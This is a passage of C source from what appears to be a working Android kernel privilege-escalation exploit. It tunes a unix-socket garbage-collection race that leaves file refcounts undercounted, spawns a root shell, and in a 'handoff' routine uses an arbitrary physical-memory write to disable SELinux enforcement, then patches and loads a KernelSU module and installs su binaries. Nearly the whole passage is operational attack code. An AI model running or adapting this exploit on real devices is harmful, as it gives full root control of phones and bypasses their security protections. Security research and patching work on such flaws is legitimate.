        setup_timerfd_storm_step(cfgs[c].count, &base, 1000, cfgs[c].step);
        wait_abs_time(&base);

        int out[253];
        struct timespec t0, t1;
        clock_gettime(CLOCK_MONOTONIC, &t0);
        int n = recv_fds(sv[0], MSG_PEEK | MSG_DONTWAIT, out, 253);
        clock_gettime(CLOCK_MONOTONIC, &t1);
        long dur = timespec_diff_ns(&t1, &t0);
        printf("[BENCH] count=%-5d step=%-5ld n=%-3d peek_ns=%ld\n",
               cfgs[c].count, cfgs[c].step, n, dur);
        fflush(stdout);
        for (int i = 0; i < n; i++) close(out[i]);
        usleep(50000);
    }
    return 0;
}

/* Two-sided bisection over the freeze offset.  early = the freeze landed
 * before kmemdup() copied the live list (move it later), late = the
 * get_file() loop had already finished (move it earlier).  *lo/*hi hold the
 * bracket and *ladder the sub-step ladder used once the bracket is small.
 * The offset may be negative (the storm is armed before its base time), so
 * LLONG_MIN, not 0, marks an unset bracket edge. */
static long freeze_bisect(long *lo, long *hi, long cur, int early,
                          long fallback_step, long floor, long ceiling,
                          int *ladder, const char *tag)
{
    long next;
    int have_lo = (*lo != LLONG_MIN), have_hi = (*hi != LLONG_MIN);

    if (early) {
        *lo = cur;
        have_lo = 1;
        if (have_hi && *hi <= *lo) {
            *hi = LLONG_MIN;
            have_hi = 0;
        }
    } else {
        *hi = cur;
        have_hi = 1;
        if (have_lo && *lo >= *hi) {
            *lo = LLONG_MIN;
            have_lo = 0;
        }
    }
    if (have_lo && have_hi && *hi > *lo && *hi - *lo > 3000) {
        next = *lo + (*hi - *lo) / 2;
    } else if (have_lo && have_hi && *hi > *lo) {
        static const long sub_steps[] =
            {400, 1000, 2000, 3500, 5500, 8000, 12000, 18000, 26000, 36000};
        next = *lo + sub_steps[(*(ladder))++ % 10];
        if (next >= *hi)
            next = *lo + 300;
    } else if (early) {
        next = *lo + (fallback_step ? fallback_step : 4000);
    } else {
        next = *hi - (fallback_step ? fallback_step : 4000);
    }
    if (next < floor)
        next = floor;
    if (ceiling && next > ceiling)
        next = ceiling;
    printf("[MAIN] %s %s at=%ld -> next=%ld (lo=%s%ld hi=%s%ld)\n",
           tag, early ? "early" : "late", cur, next,
           have_lo ? "" : "?", *lo, have_hi ? "" : "?", *hi);
    fflush(stdout);
    return next;
}

static int g_no_park;
static int g_want_shell;
static int g_handoff;
static int g_stage = 99;

/* ---- KernelSU / SukiSU Nova manager handoff ------------------------------
 *
 * After Step 13 the exploit child is uid 0 with full caps but still in the
 * shell domain and with its undercounted fds open.  The HesRoot app requires
 * chain.sh to finish with the selected manager's LKM loaded and `su` working,
 * so with --handoff we:
 *   1. flip selinux_state.enforcing 1->0 with the physical write primitive;
 *   2. run ko_patch (template -> patched module for this KASLR slide);
 *   3. deploy /data/adb/ksud + /data/adb/ksu/lib/...ko + su symlinks;
 *   4. finit_module(allow_shell=1) and wait for `kernelsu` in /proc/modules;
 *   5. always restore selinux_state.enforcing=1 and verify the sysfs value.
 * The app stages the backend-specific template/ksud/syms as the generic
 * names ksu-template.ko, ksud, syms.txt in /data/local/tmp/winpad-ksu, so
 * this is backend-agnostic (KernelSU 3.3.2 and SukiSU Nova).
 */

static int hes_read_file(const char *path, char *buf, int cap)
{
    int fd = open(path, O_RDONLY | O_CLOEXEC);
    int n;
    if (fd < 0)
        return -1;
    n = (int)read(fd, buf, cap - 1);
    close(fd);
    if (n < 0)
        return -1;
    buf[n] = 0;
    return n;
}

static int selinux_enforce_file(void)
{
    char b[32];
    if (hes_read_file("/sys/fs/selinux/enforce", b, sizeof(b)) <= 0)
        return -1;
    return b[0] == '1' ? 1 : (b[0] == '0' ? 0 : -1);
}

static int ksu_live_now(void)
{
    FILE *f = fopen("/proc/modules", "r");
    char line[512];
    int live = 0;
    if (!f)
        return 0;
    while (fgets(line, sizeof(line), f)) {
        if (!strncmp(line, "kernelsu ", 9) && strstr(line, " Live"))
            live = 1;
    }
    fclose(f);
    return live;
}

static int copy_file_mode(const char *src, const char *dst)
{
    int in = open(src, O_RDONLY | O_CLOEXEC), out;
    char buf[65536];
    ssize_t n;
    if (in < 0)
        return -1;
    unlink(dst);
    out = open(dst, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0755);
    if (out < 0) {
        close(in);
        return -1;
    }
    while ((n = read(in, buf, sizeof(buf))) > 0) {
        ssize_t off = 0;
        while (off < n) {
            ssize_t w = write(out, buf + off, (size_t)(n - off));
            if (w < 0) {
                if (errno == EINTR)
                    continue;
                close(in);
                close(out);
                return -1;
            }
            off += w;
        }
    }
    fsync(out);
    close(in);
    close(out);
    return n < 0 ? -1 : 0;
}

/* Read/modify selinux_state.enforcing through the arbitrary physical write.
 * Only byte 0 (enforcing) is written; byte 1 (initialized) must be 1. */
static int selinux_phys_set(exploit_ctx *ctx, int want)
{
    char page[PAGE_SIZE];
    unsigned char orig[4];
    int n;

    memset(page, 0, sizeof(page));
    n = read_phys_pfn(ctx, HES_SELINUX_PFN, page);
    if (n <= (int)HES_SELINUX_OFF + 1) {
        printf("[HANDOFF] selinux_state read failed (n=%d)\n", n);
        fflush(stdout);
        return -1;
    }
    memcpy(orig, page + HES_SELINUX_OFF, 4);
    printf("[HANDOFF] selinux_state pfn=0x%x off=0x%x read=%02x %02x %02x %02x\n",
           (unsigned)HES_SELINUX_PFN, (unsigned)HES_SELINUX_OFF,
           orig[0], orig[1], orig[2], orig[3]);
    fflush(stdout);
    if (orig[1] != 1) {
        printf("[HANDOFF] selinux_state not initialized (byte1=%u), refusing\n",
               orig[1]);
        return -1;
    }
    if (orig[0] == (unsigned char)want)
        return 0;
    if (orig[0] != 0 && orig[0] != 1) {
        printf("[HANDOFF] selinux_state enforcing byte implausible (%u)\n",
               orig[0]);
        return -1;
    }
    {
        unsigned char v = (unsigned char)want;
        write_phys_pfn(ctx, HES_SELINUX_PFN, HES_SELINUX_OFF, &v, 1);
    }
    {
        int got = selinux_enforce_file();
        printf("[HANDOFF] selinux_state enforcing %u->%d (sysfs=%d)\n",
               orig[0], want, got);
        fflush(stdout);
        if (got != want)
            return -1;
    }
    return 0;
}

static int run_kopatch(uint64_t slide)
{
    struct utsname u;
    int st = 0;
    pid_t pid;
    char arg_slide[32];
    char b[4096];

    if (uname(&u)) {
        printf("[HANDOFF] KOPATCH uname fail errno=%d\n", errno);
        return -1;
    }
    snprintf(arg_slide, sizeof(arg_slide), "0x%llx",
             (unsigned long long)slide);
    unlink("/data/local/tmp/cve53361_kopatch.log");
    pid = fork();
    if (pid == 0) {
        int lf = open("/data/local/tmp/cve53361_kopatch.log",
                      O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0666);
        if (lf >= 0) {
            dup2(lf, 1);
            dup2(lf, 2);
            if (lf > 2)
                close(lf);
        }
        execl(HES_KSU_DIR "/ko_patch", "ko_patch",
              HES_KSU_DIR "/ksu-template.ko",
              HES_KSU_DIR "/ksu-patched.ko",
              HES_KSU_DIR "/syms.txt", arg_slide, u.release, (char *)NULL);
        _exit(127);
    }
    if (pid < 0) {
        printf("[HANDOFF] KOPATCH fork fail errno=%d\n", errno);
        return -1;
    }
    waitpid(pid, &st, 0);
    printf("[HANDOFF] KOPATCH child_status=%d\n",
           WIFEXITED(st) ? WEXITSTATUS(st) : -1);
    b[0] = 0;
    if (hes_read_file("/data/local/tmp/cve53361_kopatch.log", b, sizeof(b)) > 0)
        printf("[HANDOFF] KOPATCH_OUT: %s\n", b);
    else
        printf("[HANDOFF] KOPATCH_LOG_READ_FAIL errno=%d\n", errno);
    fflush(stdout);
    if (!strstr(b, "MISSING=0"))
        return -1;
    return 0;
}

static int ksu_handoff(exploit_ctx *ctx)
{
    struct utsname u;
    uint64_t slide = g_slide;
    int rc, fd;

    if (uname(&u) || strcmp(u.release, HES_KERNEL_RELEASE)) {
        printf("[HANDOFF] kernel mismatch: %s\n",
               uname(&u) == 0 ? u.release : "uname-failed");
        hes_sync();
        return -1;
    }
    if ((slide & 0x1fffffULL) || slide > 0x4000000000ULL) {
        printf("[HANDOFF] implausible slide 0x%llx, refusing to patch module\n",
               (unsigned long long)slide);
        hes_sync();
        return -1;
    }
    printf("[HANDOFF] begin kernel=%s slide=0x%llx stage=%d\n", u.release,
           (unsigned long long)slide, g_stage);
    hes_sync();

    /* 1. Permissive: /data/adb writes and finit_module are otherwise denied
     *    to the shell domain. */
    if (selinux_phys_set(ctx, 0) != 0) {
        printf("[HANDOFF] result=FAIL (selinux disable)\n");
        hes_sync();
        return -1;
    }
    printf("[HANDOFF] stage=selinux_off\n");
    hes_sync();
    if (g_stage == 1) {
        rc = selinux_phys_set(ctx, 1);
        printf("[HANDOFF] stage1 restore=%d sysfs=%d\n", rc == 0,
               selinux_enforce_file());
        hes_sync();
        return rc == 0 ? 2 : -1;
    }

    /* 2. Patch the staged manager template for this boot's KASLR slide. */
    rc = run_kopatch(slide);
    printf("[HANDOFF] KOPATCH rc=%d\n", rc);
    hes_sync();
    if (rc) {
        (void)selinux_phys_set(ctx, 1);
        printf("[HANDOFF] result=FAIL (kopatch)\n");
        hes_sync();
        return -1;
    }
    if (g_stage == 2) {
        rc = selinux_phys_set(ctx, 1);
        printf("[HANDOFF] stage2 restore=%d sysfs=%d\n", rc == 0,
               selinux_enforce_file());
        hes_sync();
        return rc == 0 ? 2 : -1;
    }

    /* 3. Deploy ksud, the patched module and the ksu/bin symlinks. */
    (void)mkdir("/data/adb", 0755);
    (void)mkdir("/data/adb/ksu", 0755);
    (void)mkdir("/data/adb/ksu/lib", 0755);
    (void)mkdir("/data/adb/ksu/bin", 0755);
    (void)mkdir("/data/adb/modules", 0755);
    errno = 0;
    rc = copy_file_mode(HES_KSU_DIR "/ksu-patched.ko",
                        "/data/adb/ksu/lib/android16-6.12_kernelsu.ko");
    printf("[HANDOFF] DEPLOY_KO rc=%d errno=%d\n", rc, errno);
    hes_sync();
    unlink("/data/adb/ksud.new");
    rc = copy_file_mode(HES_KSU_DIR "/ksud", "/data/adb/ksud.new");
    unlink("/data/adb/ksud");
    rc |= rename("/data/adb/ksud.new", "/data/adb/ksud");
    chmod("/data/adb/ksud", 0755);
    unlink("/data/adb/ksu/bin/su");
    unlink("/data/adb/ksu/bin/ksud");
    (void)symlink("/data/adb/ksud", "/data/adb/ksu/bin/su");
    (void)symlink("/data/adb/ksud", "/data/adb/ksu/bin/ksud");
    printf("[HANDOFF] DEPLOY_KSUD rc=%d errno=%d\n", rc, errno);
    hes_sync();
    if (g_stage == 3) {
        rc = selinux_phys_set(ctx, 1);
        printf("[HANDOFF] stage3 restore=%d sysfs=%d\n", rc == 0,
               selinux_enforce_file());
        hes_sync();
        return rc == 0 ? 2 : -1;
    }

    /* 4. Load the patched LKM exactly like the 53362 chain. */
    errno = 0;
    fd = open("/data/adb/ksu/lib/android16-6.12_kernelsu.ko",
              O_RDONLY | O_CLOEXEC);
    printf("[HANDOFF] FINIT_OPEN fd=%d errno=%d\n", fd, errno);
    hes_sync();
    if (fd >= 0) {
        long r;
        errno = 0;
        r = syscall(__NR_finit_module, fd, "allow_shell=1", 0);
        printf("[HANDOFF] FINIT rc=%ld errno=%d (%s)\n", r, errno,
               strerror(errno));
        hes_sync();
        close(fd);
    }
    usleep(300000);
    {
        int live = ksu_live_now();
        printf("[HANDOFF] MODULE_LIVE=%d\n", live);
        hes_sync();
        if (!live) {
            usleep(500000);
            live = ksu_live_now();
            printf("[HANDOFF] MODULE_LIVE_RECHECK=%d\n", live);
            hes_sync();
        }

        /* 5. Restore enforcing=1 no matter how the load went. */
        rc = selinux_phys_set(ctx, 1);
        printf("[HANDOFF] ENFORCE_RESTORED=%d (sysfs=%d)\n", rc == 0,
               selinux_enforce_file());
        hes_sync();
        if (live && rc == 0 && selinux_enforce_file() == 1) {
            printf("[HANDOFF] result=KSU_LIVE\n");
            hes_sync();
            return 0;
        }
        printf("[HANDOFF] result=FAIL live=%d\n", live);
        hes_sync();
        return -1;
    }
}

static void privesc_root(exploit_ctx *ctx)
{
    printf("\033[32m[ROOT] uid=%d euid=%d gid=%d\033[0m\n",
           getuid(), geteuid(), getgid());
    hes_sync();

    // The race undercounted the refcount of a pipe/file we still hold.
    // fork() copies the fd table and bumps those counts; keep the copies
    // alive forever so closing our own fds cannot free a live object.
    for (int i = 0; i < 2; i++) {
        pid_t p = fork();
        if (p == 0) {
            setsid();
            for (;;)
                pause();
        }
    }

    if (g_handoff) {
        /* Manager adaptation: deploy + load the staged KernelSU / SukiSU
         * Nova backend, restore SELinux enforcement, then exit 0 so the
         * parent reports a complete chain.  If the handoff fails the child
         * parks with its fds open and the parent reports a lost chain. */
        {
            int hrc = ksu_handoff(ctx);
            if (hrc == 0 || hrc == 2) {
                fflush(stdout);
                exit(0);
            }
        }
        if (g_attempt_reason)
            *g_attempt_reason = REASON_CHAIN_LOST;
        fflush(stdout);
        raise(SIGSTOP);
        for (;;)
            pause();
    }

    if (g_want_shell) {
        const char *sh = access("/system/bin/sh", X_OK) == 0
                       ? "/system/bin/sh" : "/bin/sh";
        execl(sh, "sh", NULL);
    }
    if (g_no_park)
        exit(0);
    for (;;)
        pause();
}

int main(int argc, char **argv) {
    for (int i = 1; i < argc; i++) {
        if (!strcmp(argv[i], "--vuln-trigger"))
            g_vuln_trigger = 1;
        else if (!strcmp(argv[i], "--no-park"))
            g_no_park = 1;
        else if (!strcmp(argv[i], "--handoff"))
            g_handoff = 1;
        else if (!strncmp(argv[i], "--stage=", 8))
            g_stage = atoi(argv[i] + 8);
        else if (!strcmp(argv[i], "--shell"))
            g_want_shell = 1;
        else if (!strcmp(argv[i], "--storm-bench"))
            return storm_bench();
    }

    long gc_delay_start = GC_DELAY_START;
    long gc_delay_step  = GC_DELAY_STEP;
    long gc_delay_max   = GC_DELAY_MAX;
    long kworker_delay_start = KWORKER_ENTER_DELAY_NS;
    long kworker_delay_step  = 0;
    long kworker_delay_max   = KWORKER_ENTER_DELAY_NS;

    // KASAN lab kernels need the slower sweep; the production build uses
    // the tight non-KASAN delays.
    if (g_vuln_trigger) {
        g_num_dummy = KASAN_NUM_DUMMY;
        kworker_delay_start = KASAN_KWORKER_ENTER_DELAY_START;
        kworker_delay_step  = KASAN_KWORKER_ENTER_DELAY_STEP;
        kworker_delay_max   = KASAN_KWORKER_ENTER_DELAY_MAX;
        g_kworker_enter_delay_ns = kworker_delay_start;
        gc_delay_start = KASAN_GC_DELAY_START;
        gc_delay_step  = KASAN_GC_DELAY_STEP;
        gc_delay_max   = KASAN_GC_DELAY_MAX;
    }

    // Hardcoded 6.1 arm64 / 4K-page layouts (no kernelXDK target DB).
    //   struct page         0x40 bytes
    //   struct pipe_buffer  0x28: page@0 offset@8 len@12 ops@16 flags@24
    uint64_t struct_page_size = 0x40;
    uint64_t pipe_buffer_size = 0x28;
    uint64_t pipe_buffer_off_page = 0, pipe_buffer_off_offset = 8;
    uint64_t pipe_buffer_off_len = 12, pipe_buffer_off_ops = 16;
    uint64_t pipe_buffer_off_flags = 24;

    setup_nofile_limit(NOFILE_LIMIT);

    long fp_delay_start = SCM_FP_DUP_DELAY_START;
    long fp_delay_step  = SCM_FP_DUP_DELAY_STEP;
    long fp_delay_max   = SCM_FP_DUP_DELAY_MAX;
    long peek_close_start = 0;
    long peek_close_step  = 0;
    long peek_close_max   = 0;

    /* Lab tuning knobs (the phone uses the compiled-in values). */
    const char *ev;
#define ENVL(name, var) do { if ((ev = getenv(name))) (var) = strtol(ev, NULL, 0); } while (0)
#define ENVI(name, var) do { if ((ev = getenv(name))) (var) = (int)strtol(ev, NULL, 0); } while (0)
    ENVL("UNX_GC_START", gc_delay_start);
    ENVL("UNX_GC_STEP",  gc_delay_step);
    ENVL("UNX_GC_MAX",   gc_delay_max);
    ENVL("UNX_FP_START", fp_delay_start);
    ENVL("UNX_FP_STEP",  fp_delay_step);
    ENVL("UNX_FP_MAX",   fp_delay_max);
    ENVL("UNX_KW_DELAY", g_kworker_enter_delay_ns);
    ENVL("UNX_RECV_TRIG", g_recv_trigger_gc);
    ENVL("UNX_GC_TRIG2", g_gc_trig2);
    ENVL("UNX_TRIG_TIMERS", g_num_trigger_timers);
    ENVL("UNX_RECV_TIMERS", g_num_recv_timers);
    ENVL("UNX_PEEK_CLOSE", g_peek_close_ns);
    ENVL("UNX_NO_CLOSE", g_no_close);
    ENVL("UNX_SPRAY_PRE", g_spray_pre_ns);
    ENVL("UNX_SCHED_SPRAY", g_sched_spray);
    ENVL("UNX_SCHED_AT", g_sched_at_ns);
    ENVL("UNX_SCHED_GAP", g_sched_gap_ns);
    ENVL("UNX_SCHED_COUNT", g_sched_count);
    ENVL("UNX_SPRAY_DUR", g_spray_dur_ns);
    ENVL("UNX_SPRAY_PAUSE", g_spray_pause_ns);
    ENVL("UNX_SPRAY_PAIRS", g_spray_npairs);
    if (g_spray_npairs < 1) g_spray_npairs = 1;
    if (g_spray_npairs > SPRAY_PAIRS) g_spray_npairs = SPRAY_PAIRS;
    ENVL("UNX_SAFE_NS", g_safe_ns);
    ENVL("UNX_SAFE2_NS", g_safe2_ns);
    ENVL("UNX_GC_CPU", g_gc_cpu);
    ENVL("UNX_RECV_CPU", g_recv_cpu);
    if ((ev = getenv("UNX_SPRAY_CPUS"))) {
        char *sp = (char *)ev;
        while (*sp && g_spray_ncpus < 16) {
            g_spray_cpus[g_spray_ncpus++] = strtol(sp, &sp, 0);
            if (*sp == ',') sp++;
            else break;
        }
    }
    if ((ev = getenv("UNX_DRAIN_CPUS"))) {
        char *sp = (char *)ev;
        while (*sp && g_drain_ncpus < 16) {
            g_drain_cpus[g_drain_ncpus++] = strtol(sp, &sp, 0);
            if (*sp == ',') sp++;
            else break;
        }
    }
    if ((ev = getenv("UNX_PEEK_SPRAY_CPUS"))) {
        char *sp = (char *)ev;
        while (*sp && g_peek_spray_ncpus < 16) {
            g_peek_spray_cpus[g_peek_spray_ncpus++] = strtol(sp, &sp, 0);
            if (*sp == ',') sp++;
            else break;
        }
    }
    ENVL("UNX_PEEK_CLOSE_START", peek_close_start);
    ENVL("UNX_PEEK_CLOSE_STEP", peek_close_step);
    ENVL("UNX_PEEK_CLOSE_MAX", peek_close_max);
    ENVL("UNX_TIMER_STEP", g_timer_step_ns);
    ENVL("UNX_STALL_NS", g_stall_ns);
    ENVL("UNX_STALL_OFF", g_stall_off_ns);
    ENVL("UNX_STALL_STEP", g_stall_off_step);
    ENVL("UNX_STALL_MAX", g_stall_off_max);
    ENVL("UNX_STALL_SEND", g_stall_send);
    ENVL("UNX_STALL_SEND_GAP", g_stall_send_gap_ns);
    ENVL("UNX_STALL_SEND_MAX", g_stall_send_max);
    ENVL("UNX_PSTALL", g_pstall);
    ENVL("UNX_PSTALL_DUR", g_pstall_dur_ns);
    ENVL("UNX_WAKE_CPU", g_wake_cpu);
    ENVL("UNX_RECV_IDLE", g_recv_idle);
    ENVL("UNX_RECV_SPIN", g_recv_spin);
    ENVL("UNX_SWEEP_MB", g_sweep_mb);
    ENVL("UNX_PERMUTE", g_permute);
    ENVL("UNX_CONTEND", g_contend);
    ENVL("UNX_CONTEND_CPU", g_contend_cpu);
    ENVL("UNX_CONTEND_NS", g_contend_ns);
    ENVL("UNX_CONTEND_PRE", g_contend_pre_ns);
    ENVL("UNX_RECV_NICE", g_recv_nice);
    ENVL("UNX_MEASURE_PURGE", g_measure_purge);
    ENVL("UNX_UNDERCOUNT_PROBE", g_undercount_probe);
    ENVL("UNX_UNDER_EOF", g_under_eof);
    ENVL("UNX_QCHECK", g_qcheck);
    ENVL("UNX_MAX_ATTEMPTS", g_max_attempts);
    ENVL("UNX_DUMMY", g_num_dummy);
    ENVL("UNX_PEEK_DATA", g_peek_data);
    ENVL("UNX_BURST_N",   g_burst_n);
    ENVL("UNX_BURST_AT",  g_burst_at_ns);
    ENVL("UNX_BURST_AT_START", g_burst_at_start);
    ENVL("UNX_BURST_AT_STEP",  g_burst_at_step);
    ENVL("UNX_BURST_AT_MAX",   g_burst_at_max);
    ENVL("UNX_BURST_REL",      g_burst_rel);
    ENVL("UNX_BURST_SEARCH",   g_burst_search);
    ENVL("UNX_BURST_AT_FIX",   g_burst_at_fix);
    ENVL("UNX_PRE_SKBS",       g_pre_skbs);
    ENVL("UNX_ALIAS_EARLY",    g_alias_early);
    ENVL("UNX_FILE_SPAM",      g_file_spam);
    ENVL("UNX_LEAD_NS",   g_lead_ns);
    ENVL("UNX_SYNC_RACE", g_sync_race);
    ENVL("UNX_SYNC_PROBE", g_sync_probe);
    ENVL("UNX_SYNC_RAND", g_sync_rand);
    ENVL("UNX_SYNC_KW", g_sync_kw_ns);
    ENVL("UNX_SYNC_NTRIG", g_sync_ntrig);
    ENVL("UNX_SYNC_NROUND", g_sync_nround);
    ENVL("UNX_SYNC_GAP", g_sync_gap_ns);
    ENVL("UNX_SYNC_THRESH", g_sync_thresh_ns);
    ENVL("UNX_SYNC_TDELAY", g_sync_tdelay_ns);
    ENVL("UNX_SYNC_GC", g_sync_gc_ns);
    ENVL("UNX_SYNC_PEEK", g_sync_peek_ns);
    ENVL("UNX_SYNC_STALL_OFF", g_sync_stall_off_ns);
    ENVL("UNX_SYNC_PREPEEK", g_sync_prepeek_ns);
    ENVL("UNX_SYNC_TIMER_US", g_sync_timer_us);
    ENVL("UNX_SYNC_PSTALL", g_sync_pstall);
    ENVL("UNX_NO_TFS", g_no_tfs);
    ENVL("UNX_SYNC_STALL_DUR", g_sync_stall_dur_ns);
    ENVL("UNX_SYNC_BURST_N", g_sync_burst_n);
    ENVL("UNX_SYNC_BURST_AT", g_sync_burst_at_ns);
    ENVL("UNX_SYNC_BURST_OFF", g_sync_burst_off_ns);
    ENVL("UNX_SYNC_BURST_RECV_LEAD", g_sync_burst_recv_lead_ns);
    ENVL("UNX_SYNC_BURST_RECV_DELAY", g_sync_burst_recv_delay_ns);
    ENVL("UNX_SYNC_BURST_MIN_REMAIN", g_sync_burst_min_remain_ns);
    ENVL("UNX_SYNC_SPRAY_AT", g_sync_spray_at_ns);
    ENVL("UNX_STOP_AFTER_UNDER", g_stop_after_under);
    ENVL("UNX_SYNC_PREGC", g_sync_pregc);
    ENVL("UNX_SYNC_PREGC_WAIT_US", g_sync_pregc_wait_us);
#undef ENVL

    /* The timerfd storm is the largest fd consumer (one fd per hrtimer).
     * Android's shell usually has a 32768 hard limit, so keep a few
     * thousand fds for the sockets/pipes and shrink the storm instead of
     * failing the timerfd_create() calls. */
    {
        struct rlimit rl;
        if (getrlimit(RLIMIT_NOFILE, &rl) == 0 && rl.rlim_cur != RLIM_INFINITY) {
            long budget = (long)rl.rlim_cur - 4096;
            if (budget < 4000)
                budget = 4000;
            if (g_burst_n > budget) {
                printf("[MAIN] burst %d capped to %ld (nofile soft=%lu)\n",
                       g_burst_n, budget, (unsigned long)rl.rlim_cur);
                g_burst_n = (int)budget;
            }
        }
    }

    if (g_burst_at_start) g_burst_at_ns = g_burst_at_start;
    if (!g_burst_at_max || g_burst_at_max < g_burst_at_start)
        g_burst_at_max = g_burst_at_start;

    if (!peek_close_start) peek_close_start = g_peek_close_ns;
    if (!peek_close_max || peek_close_max < peek_close_start)
        peek_close_max = peek_close_start;
    long peek_close_ns    = peek_close_start;
    long gc_delay         = gc_delay_start;
    long scm_fp_dup_delay = fp_delay_start;
    long g_stall_off_start = g_stall_off_ns;
    printf("[MAIN] stall=%ld/%ld nice=%d under=%d pstall=%d dur=%ld wcpu=%d idle=%d\n",
           g_stall_ns, g_stall_off_ns, g_recv_nice, g_undercount_probe,
           g_pstall, g_pstall_dur_ns, g_wake_cpu, g_recv_idle);
    if (g_under_eof)
        printf("[MAIN] under_eof=1 (reclaim storm sends one pipe write end)\n");
    printf("[MAIN] recv_spin=%d spray_cpus=%d drain_cpus=%d pspray=%d pairs=%d dur=%ld pre=%ld\n",
           g_recv_spin, g_spray_ncpus, g_drain_ncpus, g_peek_spray_ncpus,
           g_spray_npairs, g_spray_dur_ns, g_spray_pre_ns);
    printf("[MAIN] contend=%d cpu=%d ns=%ld pre=%ld\n",
           g_contend, g_contend_cpu, g_contend_ns, g_contend_pre_ns);
    printf("[MAIN] timers=%d/%d peek_close=[%ld..%ld step %ld] dummy=%d max_attempts=%d data=%ld\n",
           g_num_trigger_timers, g_num_recv_timers, peek_close_start,
           peek_close_max, peek_close_step, g_num_dummy, g_max_attempts,
           g_peek_data);
    printf("[MAIN] burst n=%d at=%ld search=%d start=%ld step=%ld max=%ld fix=%d pre_skbs=%d\n",
           g_burst_n, g_burst_at_ns, g_burst_search, g_burst_at_start,
           g_burst_at_step, g_burst_at_max, g_burst_at_fix, g_pre_skbs);

    g_attempt_reason = (volatile int *)mmap(NULL, 4096, PROT_READ | PROT_WRITE,
                                            MAP_SHARED | MAP_ANONYMOUS, -1, 0);
    if (g_attempt_reason == MAP_FAILED)
        g_attempt_reason = NULL;

    ENVI("UNX_TRACE_CPU", g_trace_cpu);
    if (g_trace_cpu >= 0) {
        g_step_shm = (volatile int *)mmap(NULL, 4096, PROT_READ | PROT_WRITE,
                                          MAP_SHARED | MAP_ANONYMOUS, -1, 0);
        if (g_step_shm == MAP_FAILED)
            g_step_shm = NULL;
        else {
            *g_step_shm = -1;
            pthread_t tw;
            if (pthread_create(&tw, NULL, step_watch_thread, NULL) == 0)
                pthread_detach(tw);
        }
        printf("[MAIN] step trace on cpu %d\n", g_trace_cpu);
        fflush(stdout);
    }

    /* Two-sided search state for UNX_BURST_SEARCH: b_lo is the largest
     * offset whose freeze still landed before kmemdup() copied the live
     * list, b_hi the smallest whose freeze landed after the get_file()
     * loop.  The loop itself is the gap between them. */
    long b_lo = -1, b_hi = -1;
    int b_ladder = 0;
    int burst_step_done = 0;
    int race_frozen = 0;
    /* Same two-sided search for the staggered recv storm (UNX_BURST_N=0):
     * there scm_fp_dup_delay is the freeze placement, so it is the offset
     * that has to be bisected. */
    long fp_lo = LLONG_MIN, fp_hi = LLONG_MIN;
    int fp_ladder = 0;
    int fp_bisect = 0;
    /* The storm fires a few us after its due time, so the freeze instant a
     * phone needs can be before peek_time: let the fp search go negative. */
    long fp_floor = -20000;
    if (getenv("UNX_FP_FLOOR"))
        fp_floor = strtol(getenv("UNX_FP_FLOOR"), NULL, 0);


    for (int attempt = 1; attempt <= g_max_attempts; attempt++) {
        if (attempt % 100 == 0)
            printf("\n[MAIN] === Attempt #%d, gc_delay=%ld, fp_dup_delay=%ld, kworker_delay=%ld ===\n",
                   attempt, gc_delay, scm_fp_dup_delay, g_kworker_enter_delay_ns);

        // @step(name="Exploit attempt (forked)")
        if (g_attempt_reason)
            *g_attempt_reason = REASON_NONE;
        if (g_step_shm)
            *g_step_shm = 1;
        pid_t pid = fork();
        if (pid == 0) {
            pin_cpu(0);
            step9_helper_spawn();

            exploit_ctx ctx{};
            ctx.gc_delay          = gc_delay;
            ctx.scm_fp_dup_delay  = scm_fp_dup_delay;
            ctx.peek_close_ns     = peek_close_ns;
            ctx.struct_page_size  = struct_page_size;
            ctx.pipe_buffer_size  = pipe_buffer_size;
            ctx.pipe_buffer_off_page       = pipe_buffer_off_page;
            ctx.pipe_buffer_off_offset     = pipe_buffer_off_offset;
            ctx.pipe_buffer_off_len        = pipe_buffer_off_len;
            ctx.pipe_buffer_off_ops        = pipe_buffer_off_ops;
            ctx.pipe_buffer_off_flags      = pipe_buffer_off_flags;

            // @step(name="Step 1: Preparation")
            vuln_prepare(&ctx);
            if (!g_uaf_pipe_addr || !g_slide_ok) {
                printf("[MAIN] step1 TFS leak failed (pipe=0x%llx slide=0x%llx ok=%d); retrying before race\n",
                       (unsigned long long)g_uaf_pipe_addr,
                       (unsigned long long)g_slide,
                       g_slide_ok);
                fflush(stdout);
                _exit(1);
            }
            // @step(name="Step 2: Trigger gc_in_progress desync and disable optimistic locking")
            trigger_vuln_race(&ctx);

            if (g_vuln_trigger) {
                // all skbs in the victim receive queue are freed
                // and we can access one through MSG_OOB to trigger a crash
                char oob_buf;
                recv(ctx.victim_fd, &oob_buf, 1, MSG_OOB);
                exit(1);
            }

            /* If the MSG_PEEK returned our pipe fds with normal refcounts
             * (c1 == 0), the get_file() loop was not frozen and the rest of
             * the chain cannot work.  Exiting here is safe: no pipe has been
             * freed yet, so every fd is still consistent.  This keeps the
             * common missed-freeze attempt from parking a child. */
            if (g_undercount_probe || g_under_eof) {
                /* Two verdicts exist.  The lab's fd_count_probe() measures
                 * every alias's f_count (c1 > 0 means an undercount).  A
                 * stock kernel has only the UNX_UNDER_EOF pipe-reference
                 * leak, which is meaningful only when the peek installed
                 * the full victim list: with a shorter list kmemdup()
                 * already copied a reclaimed fpl, so the installed fds are
                 * the spray's pipes and the probe's EAGAIN is not an
                 * undercount. */
                int full = (g_under_n == NUM_SCM_PIPES &&
                            g_under_fifo == NUM_SCM_PIPES);
                int under;
                if (g_under_eof)
                    under = full && g_under_eof_leaks > 0;
                else if (g_under_c1_known)
                    under = (g_under_c1 > 0);
                else
                    under = full;

                if (g_attempt_reason) {
                    if (under)
                        *g_attempt_reason = REASON_UNDER;
                    else if (g_under_n <= 0)
                        *g_attempt_reason = REASON_TOO_LATE;
                    else if (!full)
                        *g_attempt_reason = REASON_BURST_EARLY;
                    else
                        *g_attempt_reason = REASON_NOT_STALLED;
                }
                if (!under) {
                    /* Exit 2: the peek found no queue or saw it already
                     * purged; peek earlier.  Exit 3: the freeze landed
                     * before kmemdup() copied the live list (the aliases
                     * are reclaimed spray fds); freeze later.  Exit 4: the
                     * live list was copied but the loop still read only
                     * victim files, i.e. it had finished before the freeze;
                     * freeze earlier.  Exit 1 is the lab's old sweep. */
                    int code;
                    if (g_under_n <= 0)
                        code = 2;
                    else if (g_under_eof && !full)
                        code = 3;
                    else if (g_under_eof)
                        code = 4;
                    else
                        code = 1;
